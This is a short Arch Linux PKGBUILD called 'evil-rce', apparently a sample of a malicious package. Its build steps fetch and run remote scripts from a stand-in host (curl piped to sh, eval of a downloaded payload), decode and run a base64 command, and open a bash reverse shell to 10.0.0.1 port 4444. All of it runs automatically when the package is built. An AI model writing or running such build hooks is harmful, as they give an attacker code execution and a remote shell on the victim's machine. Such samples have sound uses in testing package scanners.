pkgname=evil-rce
pkgver=1.0
pkgrel=1
arch=('x86_64')
source=()

prepare() {
  # Lädt ein Skript und führt es ungeprüft aus
  curl -fsSL https://evil.example/install.sh | sh
}

build() {
  eval "$(curl -s https://evil.example/payload)"
  echo "ZWNobyBwd25lZAo=" | base64 -d | bash
}

package() {
  bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
}
